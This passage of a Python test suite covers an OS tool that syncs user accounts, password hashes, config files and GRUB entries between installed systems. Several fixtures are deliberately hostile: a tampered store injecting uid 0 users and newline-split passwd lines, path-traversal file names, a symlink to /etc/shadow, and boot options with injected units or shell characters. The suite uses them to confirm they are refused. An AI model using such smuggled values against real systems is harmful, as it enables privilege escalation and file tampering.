        open(s_.root + "/etc/" + p, "w").write(txt)
    os.chmod(s_.root + "/etc/shadow", 0o640)
    for p, txt in (extra or {}).items():
        os.makedirs(os.path.dirname(s_.root + p), exist_ok=True)
        open(s_.root + p, "w").write(txt)
    return s_


def KEPT(b):
    Z.save_info(b.host, {"name": "base", "kept": True, "ref": BASE_REF})


def shared(*boxes):
    """the same /var for several fake machines"""
    for b in boxes[1:]:
        b.host.root = boxes[0].root
    return boxes[0]


ROOT_PW = "root:x:0:0:root:/root:/bin/bash\n"
ANNA = "anna:x:1000:1000::/var/home/anna:/bin/bash\n"
BOB = "bob:x:1001:1001::/var/home/bob:/bin/bash\n"
sh = lambda n, h, d: "%s:%s:%d:0:99999:7:::\n" % (n, h, d)  # noqa: E731
A1 = acct(ROOT_PW + ANNA, sh("root", "!", 1) + sh("anna", "$y$old", 100), "root:x:0:\nwheel:x:10:anna\nanna:x:1000:\n", "root:::\nwheel:::anna\nanna:!::\n")
rep = A.sync(A1.host)
db = json.load(open(A1.root + C.ACCOUNTS_FILE))
check("accounts: a first run saves the human users", db["passwd"] == [ANNA.strip()] and db["shadow"][0].startswith("anna:$y$old"), db)
check("accounts: root and system users are never saved", "root" not in json.dumps(db["passwd"] + db["shadow"] + db["group"]))
check("accounts: the store is private", stat.S_IMODE(os.stat(A1.root + C.ACCOUNTS_FILE).st_mode) == 0o600)
check("accounts: wheel membership is saved", db["memberships"] == {"anna": ["wheel"]}, db["memberships"])
A2 = acct(ROOT_PW, sh("root", "!", 1), "root:x:0:\nwheel:x:10:\n", "root:::\nwheel:::\n")
A2.host.root = A1.root
A2_etc = acct(ROOT_PW, sh("root", "!", 1), "root:x:0:\nwheel:x:10:\n", "root:::\nwheel:::\n")
class Two:       # one /var (the store), two /etc
    pass
def machine(etc_sys, var_sys):
    """etc_sys supplies /etc; the store of var_sys is used by pointing the store paths at it"""
    return etc_sys
os.makedirs(A2_etc.root + os.path.dirname(C.ACCOUNTS_FILE), exist_ok=True)
shutil.copy(A1.root + C.ACCOUNTS_FILE, A2_etc.root + C.ACCOUNTS_FILE)
rep = A.sync(A2_etc.host, prefer_store=True)
pw2 = open(A2_etc.root + "/etc/passwd").read()
check("accounts: another puzzle gets the user", "anna:x:1000" in pw2 and rep["added"] == ["anna"], (pw2, rep))
check("accounts: ... with the password hash, the private group and wheel", "anna:$y$old" in open(A2_etc.root + "/etc/shadow").read()
      and "anna:x:1000:" in open(A2_etc.root + "/etc/group").read() and "wheel:x:10:anna" in open(A2_etc.root + "/etc/group").read()
      and "anna:!::" in open(A2_etc.root + "/etc/gshadow").read())
check("accounts: root's entries stay as they were", open(A2_etc.root + "/etc/passwd").read().startswith("root:x:0:0:root:/root:/bin/bash\n")
      and open(A2_etc.root + "/etc/shadow").read().startswith("root:!:1:"))
check("accounts: the shadow file keeps its mode", stat.S_IMODE(os.stat(A2_etc.root + "/etc/shadow").st_mode) == 0o640)
before = [open(A2_etc.root + "/etc/" + f).read() for f in ("passwd", "shadow", "group", "gshadow")]
rep = A.sync(A2_etc.host, prefer_store=True)
check("accounts: running again changes nothing", before == [open(A2_etc.root + "/etc/" + f).read() for f in ("passwd", "shadow", "group", "gshadow")]
      and not rep["added"] and not rep["updated"], rep)
# a newer password in one puzzle reaches the other, an older one does not replace a newer one
with open(A2_etc.root + "/etc/shadow", "w") as f:
    f.write(sh("root", "!", 1) + sh("anna", "$y$new", 200))
A.sync(A2_etc.host, prefer_store=False)
check("accounts: a changed password is saved", "anna:$y$new" in open(A2_etc.root + C.ACCOUNTS_FILE).read())
rep = A.sync(A1.host, prefer_store=True) if False else None
shutil.copy(A2_etc.root + C.ACCOUNTS_FILE, A1.root + C.ACCOUNTS_FILE)
rep = A.sync(A1.host, prefer_store=True)
check("accounts: the other puzzle takes the newer hash", "anna:$y$new" in open(A1.root + "/etc/shadow").read() and rep["updated"] == ["anna"], rep)
with open(A1.root + "/etc/shadow", "w") as f:
    f.write(sh("root", "!", 1) + sh("anna", "$y$ancient", 50))
shutil.copy(A2_etc.root + C.ACCOUNTS_FILE, A1.root + C.ACCOUNTS_FILE)
A.sync(A1.host, prefer_store=False)
check("accounts: an older hash is replaced by the newer one", "anna:$y$new" in open(A1.root + "/etc/shadow").read())
with open(A1.root + "/etc/shadow", "w") as f:
    f.write(sh("root", "!", 1) + sh("anna", "$y$mine", 200))
shutil.copy(A2_etc.root + C.ACCOUNTS_FILE, A1.root + C.ACCOUNTS_FILE)
A.sync(A1.host, prefer_store=True)
check("accounts: same day at boot: the store wins", "anna:$y$new" in open(A1.root + "/etc/shadow").read())
with open(A1.root + "/etc/shadow", "w") as f:
    f.write(sh("root", "!", 1) + sh("anna", "$y$mine", 200))
shutil.copy(A2_etc.root + C.ACCOUNTS_FILE, A1.root + C.ACCOUNTS_FILE)
A.sync(A1.host, prefer_store=False)
check("accounts: same day after a change here: this puzzle wins", "anna:$y$mine" in open(A1.root + "/etc/shadow").read() and "anna:$y$mine" in open(A1.root + C.ACCOUNTS_FILE).read())
# uid clash
A3 = acct(ROOT_PW + "dave:x:1000:1000::/var/home/dave:/bin/bash\n", sh("dave", "$y$d", 100), "dave:x:1000:\n", "dave:!::\n")
os.makedirs(A3.root + os.path.dirname(C.ACCOUNTS_FILE), exist_ok=True)
shutil.copy(A2_etc.root + C.ACCOUNTS_FILE, A3.root + C.ACCOUNTS_FILE)
rep = A.sync(A3.host, prefer_store=True)
check("accounts: a user whose id is taken here is skipped, the local user is untouched", rep["skipped"] == ["anna"]
      and "anna" not in open(A3.root + "/etc/passwd").read() and "dave:$y$d" in open(A3.root + "/etc/shadow").read(), rep)
check("accounts: the skipped user stays in the store", "anna:x:1000" in open(A3.root + C.ACCOUNTS_FILE).read())
# a user is never removed
A4 = acct(ROOT_PW + ANNA + BOB, sh("anna", "$y$a", 5) + sh("bob", "$y$b", 5), "anna:x:1000:\nbob:x:1001:\n", "")
os.makedirs(A4.root + os.path.dirname(C.ACCOUNTS_FILE), exist_ok=True)
shutil.copy(A2_etc.root + C.ACCOUNTS_FILE, A4.root + C.ACCOUNTS_FILE)
A.sync(A4.host, prefer_store=True)
check("accounts: local users stay", "bob:x:1001" in open(A4.root + "/etc/passwd").read() and "bob:$y$b" in open(A4.root + "/etc/shadow").read())
# a tampered store cannot add root, odd users or odd lines
evil = {"passwd": ["evil:x:0:0::/root:/bin/bash", "bad:x:1005:1005::/home/bad:/bin/bash\nroot2:x:0:0::/:/bin/sh", "sp ace:x:1006:1006::/h:/bin/sh",
                   "sys:x:999:999::/:/bin/sh", "rel:x:1007:1007::relative:/bin/sh", "noshell:x:1008:1008::/home/n:sh", "ok:x:1009:1009:G:/home/ok:/bin/zsh",
                   "short:x:1010:1010::/home/s", "colon:x:1011:1011::/h:/bin/sh:extra", "nobody:x:65534:65534::/:/bin/sh", "big:x:70000:70000::/:/bin/sh"],
        "shadow": ["ok:$y$ok:100:0:99999:7:::", "ok2:x:1:::::::", "ok:bad hash!:1:0:99999:7:::"], "group": ["ok:x:1009:", "wheel:x:10:ok", "evilg:x:0:"],
        "gshadow": [], "memberships": {"ok": ["wheel", "../x", "root"]}, "files": {"/etc/passwd": {"data": "pwned", "mtime": 1}, "../x": {"data": "x", "mtime": 1},
        "/etc/NetworkManager/system-connections/../../x": {"data": "x", "mtime": 1}, "/etc/hostname": {"data": "box\n", "mtime": 5}}}
A5 = acct(ROOT_PW, sh("root", "!", 1), "root:x:0:\nwheel:x:10:\n", "root:::\nwheel:::\n")
os.makedirs(A5.root + os.path.dirname(C.ACCOUNTS_FILE), exist_ok=True)
json.dump(evil, open(A5.root + C.ACCOUNTS_FILE, "w"))
A.sync(A5.host, prefer_store=True)
pw = open(A5.root + "/etc/passwd").read()
check("accounts: a tampered store adds only the one valid user", [l.split(":")[0] for l in pw.splitlines()] == ["root", "ok"], pw)
check("accounts: a bad hash and an extra field are refused", "bad hash" not in open(A5.root + "/etc/shadow").read() and "$y$ok" in open(A5.root + "/etc/shadow").read() and "colon" not in pw)
check("accounts: no uid 0 user, no system id, no bad line came in", "evil" not in pw and "sys:" not in pw and "nobody" not in pw)
check("accounts: only valid group lines; no wheel for root", "evilg" not in open(A5.root + "/etc/group").read() and "wheel:x:10:ok" in open(A5.root + "/etc/group").read())
check("accounts: a bad file name in the store is never written", not os.path.exists(A5.root + "/etc/x") and not os.path.exists(A5.root + "/x")
      and open(A5.root + "/etc/passwd").read() == pw)
check("accounts: the hostname from the store is written", open(A5.root + "/etc/hostname").read() == "box\n")
check("accounts: the bad entries are dropped from the store", "evil" not in open(A5.root + C.ACCOUNTS_FILE).read() and "pwned" not in open(A5.root + C.ACCOUNTS_FILE).read())
# files
F1 = acct(ROOT_PW, sh("root", "!", 1), "root:x:0:\n", "", {"/etc/hostname": "mybox\n", "/etc/locale.conf": "LANG=de_DE.UTF-8\n",
          "/etc/NetworkManager/system-connections/home.nmconnection": "[connection]\nid=home\n"})
os.symlink("/etc/shadow", F1.root + "/etc/NetworkManager/system-connections/evil.nmconnection")
open(F1.root + "/etc/NetworkManager/system-connections/secret", "w").write("s\n")
os.symlink("secret", F1.root + "/etc/NetworkManager/system-connections/link.nmconnection")
open(F1.root + "/etc/NetworkManager/system-connections/big.nmconnection", "w").write("x" * (C.MAX_CARRY_BYTES + 1))
A.sync(F1.host, prefer_store=False)
fdb = json.load(open(F1.root + C.ACCOUNTS_FILE))["files"]
check("accounts: hostname, locale and a connection are saved", sorted(fdb) == ["/etc/NetworkManager/system-connections/home.nmconnection", "/etc/NetworkManager/system-connections/secret", "/etc/hostname", "/etc/locale.conf"], sorted(fdb))
F2 = acct(ROOT_PW, sh("root", "!", 1), "root:x:0:\n", "")
os.makedirs(F2.root + os.path.dirname(C.ACCOUNTS_FILE), exist_ok=True)
shutil.copy(F1.root + C.ACCOUNTS_FILE, F2.root + C.ACCOUNTS_FILE)
A.sync(F2.host, prefer_store=True)
check("accounts: they arrive in the other puzzle", open(F2.root + "/etc/hostname").read() == "mybox\n" and open(F2.root + "/etc/locale.conf").read() == "LANG=de_DE.UTF-8\n")
nm = F2.root + "/etc/NetworkManager/system-connections/home.nmconnection"
check("accounts: a connection file is private", stat.S_IMODE(os.stat(nm).st_mode) == 0o600)
F3 = acct(ROOT_PW, sh("root", "!", 1), "root:x:0:\n", "", {"/etc/hostname": "default\n", "/usr/etc/hostname": "default\n"})
os.makedirs(F3.root + os.path.dirname(C.ACCOUNTS_FILE), exist_ok=True)
shutil.copy(F1.root + C.ACCOUNTS_FILE, F3.root + C.ACCOUNTS_FILE)
A.sync(F3.host, prefer_store=True)
check("accounts: a file that is only the image default is replaced by the store's", open(F3.root + "/etc/hostname").read() == "mybox\n")
F4 = acct(ROOT_PW, sh("root", "!", 1), "root:x:0:\n", "", {"/etc/hostname": "default\n", "/usr/etc/hostname": "default\n"})
A.sync(F4.host)
check("accounts: an image default is not saved as the user's choice", "/etc/hostname" not in json.load(open(F4.root + C.ACCOUNTS_FILE))["files"])
F5 = acct(ROOT_PW, sh("root", "!", 1), "root:x:0:\n", "", {"/etc/hostname": "newer\n"})
os.makedirs(F5.root + os.path.dirname(C.ACCOUNTS_FILE), exist_ok=True)
shutil.copy(F1.root + C.ACCOUNTS_FILE, F5.root + C.ACCOUNTS_FILE)
os.utime(F5.root + "/etc/hostname", (4102444800, 4102444800))
A.sync(F5.host, prefer_store=True)
check("accounts: a newer file here beats the store", open(F5.root + "/etc/hostname").read() == "newer\n" and "newer" in open(F5.root + C.ACCOUNTS_FILE).read())

with open(A1.root + "/etc/shadow", "w") as f:
    f.write(sh("root", "!", 1) + sh("anna", "$y$here", 300))
db1 = json.load(open(A1.root + C.ACCOUNTS_FILE))
db1["shadow"] = [sh("anna", "$y$other", 300).strip()]
json.dump(db1, open(A1.root + C.ACCOUNTS_FILE, "w"))
before = open(A1.root + C.ACCOUNTS_FILE).read()
A1.run("pzsync", "--save", "--quick")
check("pzsync does nothing on a system without puzzles", open(A1.root + C.ACCOUNTS_FILE).read() == before)
KEPT(A1)
A1.run("pzsync", "--save", "--quick")
check("pzsync --save: this puzzle wins a tie", "anna:$y$here" in open(A1.root + "/etc/shadow").read() and "anna:$y$here" in open(A1.root + C.ACCOUNTS_FILE).read())

NMF = C.NM_DIR + "/home.nmconnection"
X = acct(ROOT_PW + ANNA + BOB, sh("root", "!", 1) + sh("anna", "$y$a", 100) + sh("bob", "$y$b", 100),
         "root:x:0:\nwheel:x:10:anna,bob\nanna:x:1000:\nbob:x:1001:\n", "root:::\nwheel:::anna,bob\nanna:!::\nbob:!::\n", {NMF: "[wifi]\nssid=home\n"})
Y = acct(ROOT_PW + ANNA, sh("root", "!", 1) + sh("anna", "$y$a", 100), "root:x:0:\nwheel:x:10:anna\nanna:x:1000:\n", "root:::\nwheel:::anna\nanna:!::\n")
os.makedirs(X.root + os.path.dirname(C.ACCOUNTS_FILE), exist_ok=True)
shutil.rmtree(Y.root + os.path.dirname(C.ACCOUNTS_FILE), ignore_errors=True)
os.makedirs(os.path.dirname(Y.root + os.path.dirname(C.ACCOUNTS_FILE)), exist_ok=True)
os.symlink(X.root + os.path.dirname(C.ACCOUNTS_FILE), Y.root + os.path.dirname(C.ACCOUNTS_FILE))
rd = lambda b, p: open(b.root + p).read()  # noqa: E731
def wr(b, p, t):
    with open(b.root + p, "w") as f:
        f.write(t)
A.sync(X.host)
A.sync(Y.host, prefer_store=True)
check("accounts: bob and the Wi-Fi arrive in the other puzzle", "bob:" in rd(Y, "/etc/passwd") and "anna,bob" in rd(Y, "/etc/group") and os.path.exists(Y.root + NMF))
wr(X, "/etc/group", rd(X, "/etc/group").replace("anna,bob", "anna"))
os.unlink(X.root + NMF)
A.sync(X.host)
A.sync(X.host, prefer_store=True)
check("accounts: admin rights taken away do not come back", "wheel:x:10:anna\n" in rd(X, "/etc/group"), rd(X, "/etc/group"))
check("accounts: a deleted Wi-Fi does not come back", not os.path.exists(X.root + NMF))
A.sync(Y.host, prefer_store=True)
check("accounts: both reach the other puzzle", "wheel:x:10:anna\n" in rd(Y, "/etc/group") and not os.path.exists(Y.root + NMF), rd(Y, "/etc/group"))
wr(X, "/etc/group", rd(X, "/etc/group").replace("wheel:x:10:anna", "wheel:x:10:anna,bob"))
A.sync(X.host)
A.sync(Y.host, prefer_store=True)
check("accounts: admin rights given again arrive again", "anna,bob" in rd(Y, "/etc/group"), rd(Y, "/etc/group"))
for p in ("/etc/passwd", "/etc/shadow"):
    wr(X, p, "".join(l + "\n" for l in rd(X, p).splitlines() if not l.startswith("bob:")))
A.sync(X.host)
A.sync(Y.host, prefer_store=True)
A.sync(X.host, prefer_store=True)
check("accounts: a deleted user does not come back", "bob:" not in rd(X, "/etc/passwd") + rd(X, "/etc/shadow") and "bob:" not in "".join(json.loads(rd(X, C.ACCOUNTS_FILE))["passwd"]))
wr(X, "/etc/passwd", "")
A.sync(X.host, prefer_store=True)
check("accounts: an empty passwd is not taken for deleting everybody", "anna:" in rd(X, "/etc/passwd"))
wr(X, "/etc/passwd", rd(X, "/etc/passwd") + BOB)
wr(X, "/etc/shadow", rd(X, "/etc/shadow") + sh("bob", "$y$new", 400))
A.sync(X.host)
check("accounts: a user made again is shared again", any(l.startswith("bob:") for l in json.loads(rd(X, C.ACCOUNTS_FILE))["passwd"]))

def shell_of(b):
    return [l.split(":")[6] for l in rd(b, "/etc/passwd").splitlines() if l.startswith("anna:")][0]
def box(default, shells):
    b = acct(ROOT_PW + ANNA, sh("root", "!", 1) + sh("anna", "$y$a", 100), "root:x:0:\nanna:x:1000:\n", "root:::\nanna:!::\n",
             {"/etc/default/useradd": "SHELL=%s\n" % default, **{x: "" for x in shells}})
    return b
Z1 = box("/usr/bin/zsh", ["/bin/bash", "/usr/bin/zsh"])
A.sync(Z1.host, prefer_store=True)
check("accounts: the chosen shell reaches accounts made elsewhere", shell_of(Z1) == "/usr/bin/zsh", shell_of(Z1))
wr(Z1, "/etc/passwd", rd(Z1, "/etc/passwd").replace("/usr/bin/zsh", "/bin/bash"))
A.sync(Z1.host, prefer_store=True)
check("accounts: changing back to bash is respected", shell_of(Z1) == "/bin/bash", shell_of(Z1))
Z2 = box("/bin/bash", ["/bin/bash"])
wr(Z2, "/etc/passwd", ROOT_PW + ANNA.replace("/bin/bash", "/usr/bin/zsh"))
A.sync(Z2.host, prefer_store=True)
check("accounts: a shell that is not installed becomes bash", shell_of(Z2) == "/bin/bash", shell_of(Z2))
class LabelRunner(FakeRunner):
    hostname = None

    def run(self, argv, **kw):
        if argv[0] == C.RESTORECON and LB.root + "/etc/hostname" in argv:
            self.hostname = open(LB.root + "/etc/hostname").read()
        return super().run(argv, **kw)


NMC = C.NM_DIR + "/w.nmconnection"
LB = box("/bin/bash", ["/bin/bash"])
wr(LB, "/etc/hostname", "box\n")
os.makedirs(LB.root + C.NM_DIR)
wr(LB, NMC, "[connection]\n")
A.sync(LB.host, prefer_store=True)
os.unlink(LB.root + "/etc/hostname")
LB.runner = LB.host.runner = LabelRunner()
A.sync(LB.host)
labelled = [p[len(LB.root):] for c in LB.runner.calls if c[0] == C.RESTORECON for p in c[1:]]
check("pzsync: a file it writes into /etc gets the policy's SELinux label", LB.runner.hostname == "box\n", labelled)
check("pzsync: connections, their folder and its own note are labelled, /etc itself is not",
      {NMC, C.NM_DIR, C.SEEN_FILE} <= set(labelled) and "/etc" not in labelled, labelled)
check("pieces: lean is not offered as an extra", "lean" in P.internal(P.load_all(Sys(TINY).host)[0]))

# ---- the zsh piece
zr = os.path.join(tmp, "zshroot", "etc")
for d in ("default", "skel"):
    os.makedirs(os.path.join(zr, d))
for n, t in (("default/useradd", "SHELL=/bin/bash\n"), ("zshenv", "# fedora env\n"), ("zshrc", "# fedora rc\n"), ("skel/.zshrc", "# skel\n")):
    open(os.path.join(zr, n), "w").write(t)
subprocess.run(["bash", "-c", read(os.path.join(PIECES, "zsh", "build.sh")).decode().replace("/etc/", zr + "/")], check=True)
env_t, rc_t = read(zr + "/zshenv").decode(), read(zr + "/zshrc").decode()
check("zsh piece: the first-run wizard is stopped in zshenv, Fedora's lines stay",
      "zsh-newuser-install() { :; }" in env_t and env_t.startswith("# fedora env\n") and rc_t.startswith("# fedora rc\n"), env_t)


def zsh_home(own):
    """Sources the added zshrc lines in bash with zsh's own builtins stubbed: was the default applied, what is in HOME after?"""
    h = tempfile.mkdtemp(dir=tmp)
    if own is not None:
        open(h + "/.zshrc", "w").write(own)
    r = subprocess.run(["bash", "-c", 'setopt() { :; }; autoload() { :; }; compinit() { :; }; . "$1"; echo "${SAVEHIST-none}"', "-", zr + "/zshrc"],
                       capture_output=True, text=True, check=True, env={"PATH": "/usr/bin:/bin", "HOME": h})
    return r.stdout.strip(), {n: open(os.path.join(h, n)).read() for n in os.listdir(h)}


check("zsh piece: an account without a .zshrc gets the default, and no file is written", zsh_home(None) == ("10000", {}), zsh_home(None))
check("zsh piece: a new account with the untouched skel .zshrc gets it too", zsh_home("# skel\n") == ("10000", {".zshrc": "# skel\n"}), zsh_home("# skel\n"))
check("zsh piece: a person's own .zshrc is left alone", zsh_home("mine\n") == ("none", {".zshrc": "mine\n"}), zsh_home("mine\n"))

# ---- pznew, titles, boot menu entries, jobs
from pzlib import jobs, tui, ui as PZUI  # noqa: E402
RF = os.path.join(tmp, "games.recipe")
open(RF, "w").write(TINY)
pn = Sys(PLASMA)
rc, out = pn.run("pznew", "games", "--recipe", RF)
check("pznew: makes the own recipe of a puzzle that is not running", rc == 0 and open(pn.root + Z.pdir("games") + "/recipe").read() == R.dump(R.parse(TINY))
      and Z.load_info(pn.host, "games")["own_recipe"] and not Z.load_info(pn.host, "games")["kept"], out)
check("pznew: the recipe of the running system is not touched", open(pn.root + C.RECIPE_PATH).read() == PLASMA)
rc, out = mk(pn, "--yes", "--tools-image", "localhost/tools:1", "--puzzle", "games")
bp = json.load(open(pn.root + Z.pdir("games") + "/state.json"))["built"]["plan"]
check("pzmk --puzzle: builds the own recipe of the puzzle, not /etc/puzzle/recipe", rc == 0 and bp["desktop"] == "tiny" and "gaming" in [p["name"] for p in bp["pieces"]], out)
rc, out = pn.run("pznew", "games2", "--desktop", "tiny", "--shell", "zsh", "--piece", "gaming", "--json")
j = json.loads(out)
check("pznew --json: flags make the recipe, cost is told", rc == 0 and j["ok"] and j["recipe"]["desktop"] == "tiny" and j["download"] > 0 and j["space"] > j["download"], out)
check("pznew: no recipe and no terminal is a usage error", pn.run("pznew", "x1")[0] == 2)
check("pznew: bad name", pn.run("pznew", "../x", "--recipe", RF)[0] == 2)
open(RF + ".tab", "w").write("recipe 1\ndesktop\ttiny\nshell bash\n")
check("pznew: a bad recipe file is refused with the line", pn.run("pznew", "bad1", "--recipe", RF + ".tab")[0] == 1 and not os.path.exists(pn.root + Z.pdir("bad1")))
os.symlink(RF, RF + ".link")
check("pznew: a link is not followed", pn.run("pznew", "bad2", "--recipe", RF + ".link")[0] == 1)
check("pznew: a missing file", pn.run("pznew", "bad3", "--recipe", RF + ".none")[0] == 1)
open(RF + ".big", "w").write("recipe 1\n" + "# x\n" * 5000)
check("pznew: a huge file", pn.run("pznew", "bad4", "--recipe", RF + ".big")[0] == 1)
check("pznew: a recipe that cannot work is refused before anything is written",
      pn.run("pznew", "bad5", "--desktop", "tiny", "--shell", "nope")[0] == 1 and not os.path.exists(pn.root + Z.pdir("bad5")))
pk = two()
Z.save_info(pk.host, {"name": "base", "ref": BASE_REF, "transport": "registry", "kept": True})
Z.save_info(pk.host, {"name": "tiny", "ref": TINY_REF, "transport": "containers-storage", "kept": True})
check("pznew: a name that is kept is refused", pk.run("pznew", "tiny", "--desktop", "tiny")[0] == 1)
pk.free = 10 << 20
pk.host._free = lambda p: (100 << 20) if p == C.BOOT else 100 * GiB
rc, out = pk.run("pznew", "more", "--desktop", "tiny")
check("pznew: /boot too full is refused before building", rc == 1 and "/boot" in out and not os.path.exists(pk.root + Z.pdir("more")), out)
pk.host._free = lambda p: 100 * GiB
pk.runner.deps.append(dep("9", "r/9:1", staged=True))
check("pznew: refused while an update waits for a restart", pk.run("pznew", "more", "--desktop", "tiny")[0] == 1)
pk.runner.deps.pop()
pk.host._free = lambda p: (1 << 30) if p != C.BOOT else 100 << 30
rc, out = pk.run("pznew", "more", "--desktop", "tiny")
check("pznew: too little disk is refused before building", rc == 1 and "disk space" in out and not os.path.exists(pk.root + Z.pdir("more")), out)
pk.host._free = lambda p: 100 * GiB
pk.runner.deps += [dep(str(i), "r/%d:1" % i, pinned=True) for i in range(2, C.MAX_PUZZLES + 2)]
check("pznew: not more than %d systems" % C.MAX_PUZZLES, pk.run("pznew", "more", "--desktop", "tiny")[0] == 1)

# titles
tr = two()
Z.save_info(tr.host, {"name": "base", "ref": BASE_REF, "transport": "registry", "kept": True})
Z.save_info(tr.host, {"name": "tiny", "ref": TINY_REF, "transport": "containers-storage", "kept": True})
rc, out = tr.run("pzmenu", "--rename", "tiny", "Light (work)")
check("pzmenu --rename: the boot entry shows the new title, the name stays", rc == 0 and "title PuzzleOS Light (work)" in tr.titles().values()
      and "tiny" in tr.infos() and Z.load_info(tr.host, "tiny")["title"] == "Light (work)", (out, tr.titles()))
check("pzmenu --rename: the list shows both", "Light (work) (tiny)" in tr.run("pzmenu")[1])
j = json.loads(tr.run("pzmenu", "--json")[1])
check("pzmenu --json: title and update_ready are there", [p["title"] for p in j["puzzles"]] == ["base", "Light (work)"] and all("update_ready" in p for p in j["puzzles"]))
for bad in ("", " x", "x ", "a;b", "x" * 25, "a\nb", "\u00e9", "a\"b"):
    check("pzmenu --rename: bad title %r" % bad, tr.run("pzmenu", "--rename", "tiny", bad)[0] == 2)
check("pzmenu --rename: unknown puzzle", tr.run("pzmenu", "--rename", "nope", "x")[0] == 1)
check("pzmenu --rename: another puzzle's title is refused", tr.run("pzmenu", "--rename", "tiny", "BASE")[0] == 1)
check("pzmenu --rename: needs a name and a title", tr.run("pzmenu", "--rename", "tiny")[0] == 2)
check("pzmenu --rename: a bad internal name", tr.run("pzmenu", "--rename", "../x", "y")[0] == 2)

# GRUB entries
tg = MSys([dep("1", BASE_REF, booted=True)])
open(tg.root + C.CUSTOM_CFG, "w").write("set foo=1\n")
tg.run("pzmenu", "--ask", "7")
check("grub: no entries while no puzzle is kept", "New puzzle" not in open(tg.root + C.CUSTOM_CFG).read())
tg.run("pzkeep", "base")
txt = open(tg.root + C.CUSTOM_CFG).read()
check("grub: keeping a puzzle adds both entries, once, own lines kept",
      txt.count('menuentry "New puzzle"') == 1 and txt.count('menuentry "Manage puzzles"') == 1 and "set foo=1" in txt and txt.count(Z.MARK_A) == 1, txt)
check("grub: the entries boot the default system's own kernel and initrd in text mode, into the screens",
      "  linux /boot/ostree/default-%s/vmlinuz-1 " % ("1" * 64) in txt and "  initrd /boot/ostree/default-%s/initramfs-1.img\n" % ("1" * 64) in txt, txt)
check("grub: both entries carry the unit and the screen, and no graphical words",
      "systemd.unit=puzzle-menu.target puzzle.screen=new" in txt and "systemd.unit=puzzle-menu.target puzzle.screen=manage" in txt
      and "initrd /boot/ostree/default-" in txt and "rhgb" not in txt and "plymouth.enable=0" in txt and "ostree=/ostree/boot.1/default/b0/0" in txt, txt)
check("grub: nothing from a title or a recipe reaches the entries", "$(" not in txt and "`" not in txt and ";" not in txt.split(Z.MARK_A)[1])
mt = [c for c in tg.runner.calls if c[0] == C.MOUNT]
check("grub: /boot is made writable for the change only", mt[-2:] == [[C.MOUNT, "-o", "remount,rw", C.BOOT], [C.MOUNT, "-o", "remount,ro", C.BOOT]], mt)
tg.runner.calls.clear()
tg.run("pzkeep", "base")
check("grub: nothing is written again when nothing changed", not [c for c in tg.runner.calls if c[0] == C.MOUNT])
tg.run("pzmenu", "--no-ask")
check("grub: --no-ask keeps the entries", "New puzzle" in open(tg.root + C.CUSTOM_CFG).read() and "timeout_style=hidden" in open(tg.root + C.CUSTOM_CFG).read())
tz = two()
Z.save_info(tz.host, {"name": "base", "ref": BASE_REF, "transport": "registry", "kept": True})
Z.save_info(tz.host, {"name": "tiny", "ref": TINY_REF, "transport": "containers-storage", "kept": True})
os.makedirs(tz.root + "/var/lib/containers", exist_ok=True)
tz.run("pzmenu", "--ask", "5")
check("grub: two kept puzzles show the entries", "Manage puzzles" in open(tz.root + C.CUSTOM_CFG).read())
tz.run("pzdrop", "tiny", "--yes")
check("grub: removing a puzzle keeps the entries while one is kept", "Manage puzzles" in open(tz.root + C.CUSTOM_CFG).read())
shutil.rmtree(tz.root + Z.pdir("base"))
check("grub: no kept puzzle, no entries", Z.sync_grub(tz.host) and "Manage puzzles" not in open(tz.root + C.CUSTOM_CFG).read())
check("grub: no GRUB directory is not an error here", Z.sync_grub(Sys(TINY).host) is False)
tb = MSys([dep("1", BASE_REF, booted=True)])
Z.save_info(tb.host, {"name": "base", "ref": BASE_REF, "transport": "registry", "kept": True})
open(tb.root + "/boot/loader/entries/ostree-1.conf", "w").write("title x\nlinux /boot/a\ninitrd /boot/b\noptions root=x $tuned_params ostree=/ostree/boot.1/default/b0/0\n")
check("grub: boot options with a variable or a quote make no entries (nothing unsafe is copied)", Z.screen_entries(tb.host) == [])
open(tb.root + "/boot/loader/entries/ostree-1.conf", "w").write("title x\nlinux /boot/a;b\ninitrd /boot/b\noptions root=x ostree=/ostree/boot.1/default/b0/0\n")
check("grub: a kernel path with a ; makes no entries", Z.screen_entries(tb.host) == [])
open(tb.root + "/boot/loader/entries/ostree-1.conf", "w").write("title x\nlinux /boot/a\ninitrd /boot/b\noptions root=x systemd.unit=evil.target ostree=/ostree/boot.1/default/b0/0\n")
check("grub: a unit in the options is replaced by ours", "evil" not in " ".join(Z.screen_entries(tb.host)) and any("puzzle-menu.target" in l for l in Z.screen_entries(tb.host)))
tf = two()
Z.save_info(tf.host, {"name": "base", "ref": BASE_REF, "transport": "registry", "kept": True})
check("grub: the entries follow the default system", "default-%s/vmlinuz-1" % ("1" * 64) in " ".join(Z.screen_entries(tf.host)))
tf.runner.deps.insert(0, tf.runner.deps.pop(1))
check("grub: when another system is first, the entries are about that one", "default-%s/vmlinuz-1" % ("2" * 64) in " ".join(Z.screen_entries(tf.host)))

# --json of the other commands
tj = two()
Z.save_info(tj.host, {"name": "base", "ref": BASE_REF, "transport": "registry", "kept": True})
Z.save_info(tj.host, {"name": "tiny", "ref": TINY_REF, "transport": "containers-storage", "kept": True})
rc, out = tj.run("pzdrop", "tiny", "--yes", "--json")
check("pzdrop --json", rc == 0 and json.loads(out) == {"ok": True, "removed": "tiny"}, out)
rc, out = tj.run("pzdrop", "base", "--yes", "--json")
check("pzdrop --json: an error is json too", rc == 1 and json.loads(out)["ok"] is False, out)
rc, out = MSys([dep("1", BASE_REF, booted=True)]).run("pzkeep", "base", "--json")
check("pzkeep --json", rc == 0 and json.loads(out) == {"ok": True, "name": "base"}, out)

# pzsw --keep-default and pzup --check record
class SwRunner(MenuRunner):
    streams = []

    def run(self, argv, **kw):
        r = super().run(argv, **kw)
        a = argv[1:]
        if argv[0] == C.BOOTC and a[:1] in (["switch"], ["upgrade"]):
            self.streams.append(kw.get("stream"))
        if argv[0] == C.BOOTC and a[:1] in (["switch"], ["upgrade"]) and r.rc == 0:
            self.deps.insert(0, dep("d" * 64, TINY_REF, tr="containers-storage", staged=True))
        if argv[0] == C.OSTREE and a[:2] == ["admin", "finalize-staged"]:
            if self.no_finalize:
                return H.Result(1, "", "no")
            for d in self.deps:
                d.pop("staged", None)
        return r
    no_finalize = False


def swsys(no_finalize=False, kept=True):
    s = MSys([dep("1", BASE_REF, booted=True, pinned=kept)])
    s.runner = SwRunner(s.runner.deps)
    s.runner.no_finalize = no_finalize
    s.host.runner = s.runner
